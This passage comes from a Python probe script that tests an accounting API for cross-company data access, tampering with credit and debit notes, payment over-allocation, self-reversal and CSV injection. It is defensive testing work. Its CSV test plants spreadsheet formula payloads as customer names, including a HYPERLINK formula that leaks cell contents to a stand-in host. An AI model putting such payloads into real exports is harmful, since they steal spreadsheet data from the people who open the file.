    f"H's own credit note {note.status_code}; B credits, refunds, reads one, lists the order's -> {codes}; B lists {seen}; "
    f"H's advance {adv_before} -> {adv_after}")
codes = [c.request(m, f"/credit-notes/{note_id}", headers=hH, json={"total": "0"}).status_code for m in ("PATCH", "PUT", "DELETE")]
codes += [c.post(note_path, headers=hH).status_code, c.post(note_path, headers={**hH, "Idempotency-Key": "probe-cn-2"}).status_code,
          c.post(f"/receipts/{h_adv['id']}/refunds", headers=hH, json={"amount": str(D(adv_after) + D("0.01")),
                 "method": "bank", "reason": "probe"}).status_code,
          c.post(f"/receipts/{own['id']}/refunds", headers=h_acct, json={"amount": "1", "method": "cash", "reason": "probe"}).status_code]
notes = c.get(f"/sales-orders/{so['id']}/credit-notes", headers=hH).json()
inv_now = c.get(f"/invoices/{inv['id']}", headers=hH).json()
adv_now = c.get(f"/receipts/{h_adv['id']}", headers=hH).json()
rec("51 a credit note is changed, deleted or issued twice, or a refund exceeds the advance or is the author's own",
    any(x < 300 for x in codes) or len(notes) != 1 or D(inv_now["credited"]) > D(inv_now["total"])
    or D(adv_now["refunded"]) > 0 or adv_now["unallocated"] != adv_after,
    f"patch, put, delete, again, again with a new key, refund past the advance, the author's own refund -> {codes}; "
    f"{len(notes)} credit notes; invoice credited {inv_now['credited']} of {inv_now['total']}; advance refunded "
    f"{adv_now['refunded']}")
c.post("/users", headers=hH, json={"email": "sales@h.com", "password": PW, "role": "sales"}); h_sales = login("sales@h.com")
c.post(f"/sales-orders/{other['id']}/shipments/{s3['id']}/invoice", headers=hH)
ret2 = c.post(f"/sales-orders/{other['id']}/shipments/{s3['id']}/returns", headers=hH, json={
    "lines": [{"line_id": s3["lines"][0]["id"], "qty": "1"}], "reason": "probe"}).json()
quar = c.post("/warehouses", headers=hH, json={"code": "QUAR", "name": "Returns quarantine", "sellable": False}).json()
spare = c.post("/warehouses", headers=hH, json={"code": "SPARE2", "name": "Spare"}).json()
draft = c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": spare["id"],
               "lines": [{"item_id": H["steel"], "qty": "1", "unit_price": "50"}]}).json()
c.patch(f"/warehouses/{spare['id']}", headers=hH, json={"sellable": False})
codes = [c.post(f"/sales-orders/{so['id']}/returns/{h_ret['id']}/reverse", headers=hH, json={"reason": "probe"}).status_code,
         c.post(f"/sales-orders/{other['id']}/returns/{ret2.get('id', 0)}/reverse", headers=h_sales, json={"reason": "probe"}).status_code,
         c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": quar["id"],
                "lines": [{"item_id": H["steel"], "qty": "1", "unit_price": "50"}]}).status_code,
         c.post(f"/sales-orders/{draft['id']}/confirm", headers=hH).status_code,
         c.patch(f"/warehouses/{quar['id']}", headers=h_sales, json={"sellable": True}).status_code]
statuses = [r["status"] for o in (so, other) for r in c.get(f"/sales-orders/{o['id']}/returns", headers=hH).json()]
sellable = {w["code"]: w["sellable"] for w in c.get("/warehouses", headers=hH).json()}
rec("52 a credited return is reversed, a sales user reverses one, or stock is sold from a warehouse not for sale",
    "id" not in ret2 or any(x < 300 for x in codes) or "reversed" in statuses or sellable.get("QUAR") is not False,
    f"reverse the credited return, a sales user reverses, an order at quarantine, confirm at a warehouse made not for "
    f"sale, a sales user makes quarantine sellable -> {codes}; returns {statuses}; quarantine sellable {sellable.get('QUAR')}")
# 53-54 AR aging (roadmap 1.8): a company sees only its own customers' debts, equal to its own 1100; another company's
# customer is not found; a sales user reads none; in the CSV a customer named like a formula is text, never a formula
ratelimit.current().reset()
h_aging, b_aging = c.get("/reports/ar-aging", headers=hH).json(), c.get("/reports/ar-aging", headers=hB).json()
h_customers = {p["id"] for p in c.get("/partners", headers=hH).json() if p["kind"] == "customer"}
b_ids = {x["customer_id"] for x in b_aging.get("customers", [])}
b_1100 = next(D(a["balance"]) for a in c.get("/reports/trial-balance", headers=hB).json()["accounts"] if a["code"] == "1100")
codes = [c.get("/reports/ar-aging", headers=hB, params={"customer_id": H["cust"]}).status_code,
         c.get("/reports/ar-aging", headers=hB, params={"customer_id": H["cust"], "format": "csv"}).status_code,
         c.get("/reports/ar-aging", headers=h_sales).status_code,
         c.get("/reports/ar-aging", headers=h_sales, params={"format": "csv"}).status_code]
rec("53 another company's customers' debts are read in the AR aging, or a sales user reads it",
    any(x < 300 for x in codes) or bool(b_ids & h_customers) or b_aging.get("matches") is not True
    or D(b_aging["totals"]["total"]) != b_1100 or h_aging.get("matches") is not True,
    f"B filters by H's customer (JSON, CSV), H's sales user (JSON, CSV) -> {codes}; B sees H's customers "
    f"{sorted(b_ids & h_customers)}; B's total {b_aging.get('totals', {}).get('total')} against its 1100 {b_1100}, "
    f"matches {b_aging.get('matches')}; H matches {h_aging.get('matches')}")
import csv as _csv, io as _io
buy(H, H["steel"], "4")
names = ['=HYPERLINK("http://evil.invalid/?leak="&A1,"Open")', "+1-2", "-2+3", "@SUM(1)", "\tTAB", "\rCR"]
for i, name in enumerate(names):
    cid = mk(hH, "/partners", {"kind": "customer", "name": name, "state_code": "27"})
    o = c.post("/sales-orders", headers=hH, json={"customer_id": cid, "warehouse_id": H["wh"], "lines": [
        {"item_id": H["steel"], "qty": "0.5", "unit_price": "10"}]}).json()
    c.post(f"/sales-orders/{o['id']}/confirm", headers=hH)
    sh = c.post(f"/sales-orders/{o['id']}/shipments", headers=hH, json={"lines": [{"line_id": o["lines"][0]["id"], "qty": "0.5"}]}).json()
    c.post(f"/sales-orders/{o['id']}/shipments/{sh['id']}/invoice", headers=hH)
got = c.get("/reports/ar-aging", headers=hH, params={"format": "csv"})
cells = list(_csv.reader(_io.StringIO(got.content.decode("utf-8").lstrip("\ufeff"))))
text = [x for row in cells[1:] for x in row[1:4]]
raw = [x for x in text if x[:1] in ("=", "+", "-", "@", "\t", "\r")]
money = [x for row in cells[1:] for x in row[8:] if x]
unsafe_money = [x for x in money if not all(ch.isdigit() or ch == "." for ch in x)]
shown = sum(any(x == "'" + n for x in text) for n in names)
rec("54 a customer named like a formula reaches the AR aging CSV as a formula (CSV injection)",
    got.status_code != 200 or bool(raw) or bool(unsafe_money) or shown != len(names),
    f"CSV {got.status_code}, {len(cells) - 1} rows; text cells starting with = + - @ tab CR: {raw!r}; "
    f"money cells not plain decimals: {unsafe_money!r}; {shown} of {len(names)} names written with an apostrophe")
# 55-57 returns to vendor and debit notes (roadmap 1.9): goods go back only against the PO's own posted receipt lines,
# never more than received less earlier returns, never from another company's warehouse, never reserved stock; a debit
# note is never changed, deleted or raised twice; a sales user returns nothing, nobody reverses their own return unless
# an admin, and a return with a debit note stands
ratelimit.current().reset()
def send_back(h, po_id, line_id, qty, **extra):
    return c.post(f"/purchase-orders/{po_id}/returns", headers=h, json={
        "lines": [{"receipt_line_id": line_id, "qty": qty}], "reason": "probe", **extra})
rv_po, _ = buy(H, H["steel"], "5")
[rv_rec] = c.get(f"/purchase-orders/{rv_po['id']}/receipts", headers=hH).json()
other_po, _ = buy(H, H["steel"], "2")
[other_rec] = c.get(f"/purchase-orders/{other_po['id']}/receipts", headers=hH).json()
b_po, _ = buy(B, B["steel"], "2")
[b_rec] = c.get(f"/purchase-orders/{b_po['id']}/receipts", headers=hB).json()
line = rv_rec["lines"][0]["id"]
first = send_back(hH, rv_po["id"], line, "2").status_code
codes = [send_back(hH, rv_po["id"], line, "4").status_code,                         # 3 left of 5
         send_back(hH, rv_po["id"], other_rec["lines"][0]["id"], "1").status_code,   # another PO's receipt line
         send_back(hH, rv_po["id"], b_rec["lines"][0]["id"], "1").status_code,       # another company's receipt line
         send_back(hB, rv_po["id"], line, "1").status_code,                          # company B on H's PO
         send_back(hH, rv_po["id"], line, "1", warehouse_id=B["wh"]).status_code,    # from B's warehouse
         c.get(f"/purchase-orders/{rv_po['id']}/returns", headers=hB).status_code]
returned_now = c.get(f"/purchase-orders/{rv_po['id']}", headers=hH).json()["lines"][0].get("returned_qty")
consistent = c.get("/reports/stock-ledger/reconcile", headers=hH).json()["consistent"]
rec("55 more goes back than was received less returns, or against another PO's, company's receipt or warehouse",
    first != 201 or any(x < 300 for x in codes) or returned_now != "2.0000" or not consistent,
    f"first {first}; 4 of 3 left, another PO's line, B's line, B on H's PO, from B's warehouse, B lists H's -> {codes}; "
    f"returned {returned_now} of 5; stock consistent {consistent}")
rw = c.post("/warehouses", headers=hH, json={"code": "RV", "name": "Returns probe"}).json()
dn_po, _ = buy(H, H["steel"], "5", wh=rw["id"])
[dn_rec] = c.get(f"/purchase-orders/{dn_po['id']}/receipts", headers=hH).json()
dn_line = dn_rec["lines"][0]["id"]
c.post(f"/purchase-orders/{dn_po['id']}/bills", headers=hH, json={"vendor_ref": "PROBE-DN", "bill_date": dn_rec["posting_date"],
       "lines": [{"line_id": dn_po["lines"][0]["id"], "qty": "5", "unit_price": "10"}]})
hold = c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": rw["id"],
              "lines": [{"item_id": H["steel"], "qty": "4", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{hold['id']}/confirm", headers=hH)                           # 4 of 5 reserved
codes = [send_back(hH, dn_po["id"], dn_line, "2").status_code,                     # only 1 available
         send_back(hH, dn_po["id"], dn_line, "1", warehouse_id=spare["id"]).status_code]   # none there
dn_ret = c.post(f"/purchase-orders/{dn_po['id']}/returns", headers={**hH, "Idempotency-Key": "probe-rv-1"},
                json={"lines": [{"receipt_line_id": dn_line, "qty": "1"}], "reason": "probe"})
again = c.post(f"/purchase-orders/{dn_po['id']}/returns", headers={**hH, "Idempotency-Key": "probe-rv-1"},
               json={"lines": [{"receipt_line_id": dn_line, "qty": "1"}], "reason": "probe"})
dn = (dn_ret.json().get("debit_note") or {}) if dn_ret.status_code == 201 else {}
dn_id = dn.get("id", 0)
codes += [c.request(m, f"/debit-notes/{dn_id}", headers=hH, json={"total": "0"}).status_code for m in ("PATCH", "PUT", "DELETE")]
codes += [c.post(f"/debit-notes/{dn_id}/supplier-credit-note", headers=hB, json={"ref": "B"}).status_code,
          c.get(f"/debit-notes/{dn_id}", headers=hB).status_code]
first_ref = c.post(f"/debit-notes/{dn_id}/supplier-credit-note", headers=hH, json={"ref": "SUP-CN-1"}).status_code
codes.append(c.post(f"/debit-notes/{dn_id}/supplier-credit-note", headers=hH, json={"ref": "SUP-CN-2"}).status_code)
notes = [n for n in c.get("/debit-notes", headers=hH).json() if n["po_id"] == dn_po["id"]]
reserved_left = next((r for r in c.get("/reports/stock", headers=hH).json() if r["sku"] == "STEEL"), {}).get("reserved")
rec("56 a return takes reserved stock or stock not there, or a debit note is changed, deleted or raised twice",
    dn_ret.status_code != 201 or not dn_id or again.json() != dn_ret.json() or any(x < 300 for x in codes)
    or first_ref != 200 or len(notes) != 1 or notes[0]["supplier_credit_ref"] != "SUP-CN-1" or D(notes[0]["total"]) <= 0,
    f"2 with 1 available, 1 from an empty warehouse, patch, put, delete, B records and reads, a second credit note "
    f"number -> {codes}; return {dn_ret.status_code}, retried with its key the same {again.json() == dn_ret.json()}; "
    f"{len(notes)} debit notes for the PO; recorded once {first_ref}; reserved {reserved_left}")
c.post("/users", headers=hH, json={"email": "buyer@h.com", "password": PW, "role": "purchaser"}); h_buyer = login("buyer@h.com")
own_ret = send_back(h_buyer, rv_po["id"], line, "1").json()
dn_bill = c.get(f"/purchase-orders/{dn_po['id']}/bills", headers=hH).json()[0]["id"]
codes = [send_back(h_sales, rv_po["id"], line, "1").status_code,
         c.post(f"/purchase-orders/{rv_po['id']}/returns/{own_ret.get('id', 0)}/reverse", headers=h_buyer,
                json={"reason": "probe"}).status_code,
         c.post(f"/purchase-orders/{rv_po['id']}/returns/{own_ret.get('id', 0)}/reverse", headers=hB,
                json={"reason": "probe"}).status_code,
         c.post(f"/purchase-orders/{dn_po['id']}/returns/{dn_ret.json().get('id', 0)}/reverse", headers=h_acct,
                json={"reason": "probe"}).status_code,
         c.post(f"/purchase-orders/{dn_po['id']}/bills/{dn_bill}/reverse", headers=h_acct, json={"reason": "probe"}).status_code,
         c.post(f"/purchase-orders/{rv_po['id']}/receipts/{rv_rec['id']}/reverse", headers=h_acct, json={"reason": "probe"}).status_code]
statuses = [r["status"] for p_ in (rv_po, dn_po) for r in c.get(f"/purchase-orders/{p_['id']}/returns", headers=hH).json()]
adv = c.get("/reports/supplier-advances", headers=hH).json()
rec("57 a sales user returns goods, an author reverses their own return, or a return with a debit note is reversed",
    "id" not in own_ret or any(x < 300 for x in codes) or "reversed" in statuses or adv.get("matches") is not True,
    f"sales user returns, the purchaser reverses their own, B reverses H's, the accountant reverses one with a debit "
    f"note, its bill, a receipt with returns -> {codes}; returns {statuses}; supplier advances match {adv.get('matches')}")
# 58-60 supplier payments (roadmap 1.10): over-allocation, another company's bills, self-reversal
ratelimit.current().reset()
def billed_po(w, h, qty, ref):
    p_, _ = buy(w, w["steel"], qty)
    b_ = c.post(f"/purchase-orders/{p_['id']}/bills", headers=h, json={"vendor_ref": ref, "bill_date": TODAY,
                "lines": [{"line_id": p_["lines"][0]["id"], "qty": qty, "unit_price": "10"}]}).json()
    return p_, b_
pay_po, pay_bill = billed_po(H, hH, "3", "PV-PROBE-1")                    # 30.00 owed
_, b_bill = billed_po(B, hB, "2", "PV-PROBE-B")                           # B's bill: 20.00
pv = lambda h, **body: c.post("/supplier-payments", headers=h, json={"method": "bank", **body})
codes = [pv(hH, vendor_id=H["vendor"], amount="40", allocations=[{"bill_id": pay_bill.get("id", 0), "amount": "30.01"}]).status_code,
         pv(hH, vendor_id=H["vendor"], amount="10", allocations=[{"bill_id": pay_bill.get("id", 0), "amount": "20"}]).status_code,
         pv(hH, vendor_id=H["vendor"], amount="40", allocations=[{"bill_id": pay_bill.get("id", 0), "amount": "20"},
                                                                 {"bill_id": pay_bill.get("id", 0), "amount": "20"}]).status_code]
open_after = next((b_["balance"] for b_ in c.get(f"/purchase-orders/{pay_po['id']}/bills", headers=hH).json()), None)
rec("58 a supplier payment applies more than a bill leaves open, more than itself, or a bill twice",
    any(x < 300 for x in codes) or open_after != "30.00",
    f"30.01 on a 30.00 bill, 20 of a 10 payment, the same bill twice -> {codes}; the bill still open {open_after}")
codes = [pv(hH, vendor_id=H["vendor"], amount="5", allocations=[{"bill_id": b_bill.get("id", 0), "amount": "5"}]).status_code,
         pv(hH, vendor_id=B["vendor"], amount="5").status_code,
         c.get(f"/vendors/{B['vendor']}/open-bills", headers=hH).status_code]
mine = pv(hH, vendor_id=H["vendor"], amount="5", allocations=[]).json()
codes += [c.get(f"/supplier-payments/{mine.get('id', 0)}", headers=hB).status_code,
          c.post(f"/supplier-payments/{mine.get('id', 0)}/allocations", headers=hB).status_code,
          c.post(f"/supplier-payments/{mine.get('id', 0)}/reverse", headers=hB, json={"reason": "probe"}).status_code]
b_open = next((b_["balance"] for b_ in c.get(f"/purchase-orders/{b_bill.get('po_id', 0)}/bills", headers=hB).json()), None)
rec("59 a supplier payment reaches another company's bill, supplier or payment",
    any(x < 400 for x in codes) or b_open != "20.00",
    f"H pays B's bill, B's supplier, reads B's open bills; B reads, allocates, reverses H's payment -> {codes}; "
    f"B's bill still open {b_open}")
own_pv = pv(h_acct, vendor_id=H["vendor"], amount="12").json()
own_alloc = (own_pv.get("allocations") or [{"id": 0}])[0]
codes = [c.post(f"/supplier-payments/{own_pv.get('id', 0)}/allocations/{own_alloc['id']}/reverse", headers=h_acct,
                json={"reason": "probe"}).status_code,
         c.post(f"/supplier-payments/{own_pv.get('id', 0)}/reverse", headers=h_acct, json={"reason": "probe"}).status_code,
         c.post(f"/supplier-payments/{own_pv.get('id', 0)}/reverse", headers=h_sales, json={"reason": "probe"}).status_code,
         pv(h_sales, vendor_id=H["vendor"], amount="1").status_code]
still = c.get(f"/supplier-payments/{own_pv.get('id', 0)}", headers=hH).json().get("status")
adv = c.get("/reports/supplier-advances", headers=hH).json()
rec("60 an accountant reverses their own supplier payment or its allocation, or a sales user pays or reverses one",
    "id" not in own_pv or any(x < 300 for x in codes) or still != "posted" or adv.get("matches") is not True,
    f"own allocation off, own reversal, sales reverses, sales pays -> {codes}; the payment {still}; "
    f"supplier advances match {adv.get('matches')}")
# 61 reversals in the screens (roadmap 1.11): can_reverse is only a read field; a user it says no to, calling the
# endpoint anyway, is refused, and another company never even reads it
ratelimit.current().reset()
buy(H, H["steel"], "3")
rs = c.post("/sales-orders", headers=hH, json={"customer_id": H["cust"], "warehouse_id": H["wh"],
            "lines": [{"item_id": H["steel"], "qty": "1", "unit_price": "50"}]}).json()
c.post(f"/sales-orders/{rs.get('id', 0)}/confirm", headers=hH)
c.post(f"/sales-orders/{rs.get('id', 0)}/ship", headers=hH, json={})
[rs_ship] = c.get(f"/sales-orders/{rs.get('id', 0)}/shipments", headers=hH).json() or [{"id": 0}]
seen = {name: next(iter(c.get(f"/sales-orders/{rs.get('id', 0)}/shipments", headers=h).json() or [{}]), {}).get("can_reverse")
        for name, h in (("sales", h_sales), ("accountant", h_acct))}
codes = [c.post(f"/sales-orders/{rs.get('id', 0)}/shipments/{rs_ship['id']}/reverse", headers=h_sales,
                json={"reason": "probe"}).status_code,
         c.get(f"/sales-orders/{rs.get('id', 0)}/shipments", headers=hB).status_code,
         c.post(f"/sales-orders/{rs.get('id', 0)}/shipments/{rs_ship['id']}/reverse", headers=hB,
                json={"reason": "probe"}).status_code,
         c.post(f"/supplier-payments/{own_pv.get('id', 0)}/reverse", headers=h_acct, json={"reason": "probe"}).status_code]
own_seen = c.get(f"/supplier-payments/{own_pv.get('id', 0)}", headers=h_acct).json().get("can_reverse")
after = [s_["status"] for s_ in c.get(f"/sales-orders/{rs.get('id', 0)}/shipments", headers=hH).json()]
rec("61 a reversal the screens do not offer is made by calling the endpoint, or another company reads the offer",
    seen != {"sales": False, "accountant": True} or own_seen is not False or any(x < 400 for x in codes)
    or after != ["posted"],
    f"can_reverse as sales / accountant {seen}, on one's own payment {own_seen}; sales reverses, B reads and reverses, "
    f"the accountant reverses their own payment -> {codes}; the shipment {after}")
print("\nSUMMARY:", sum(h for _, h, _ in res), "of", len(res), "probes succeeded as attacks")
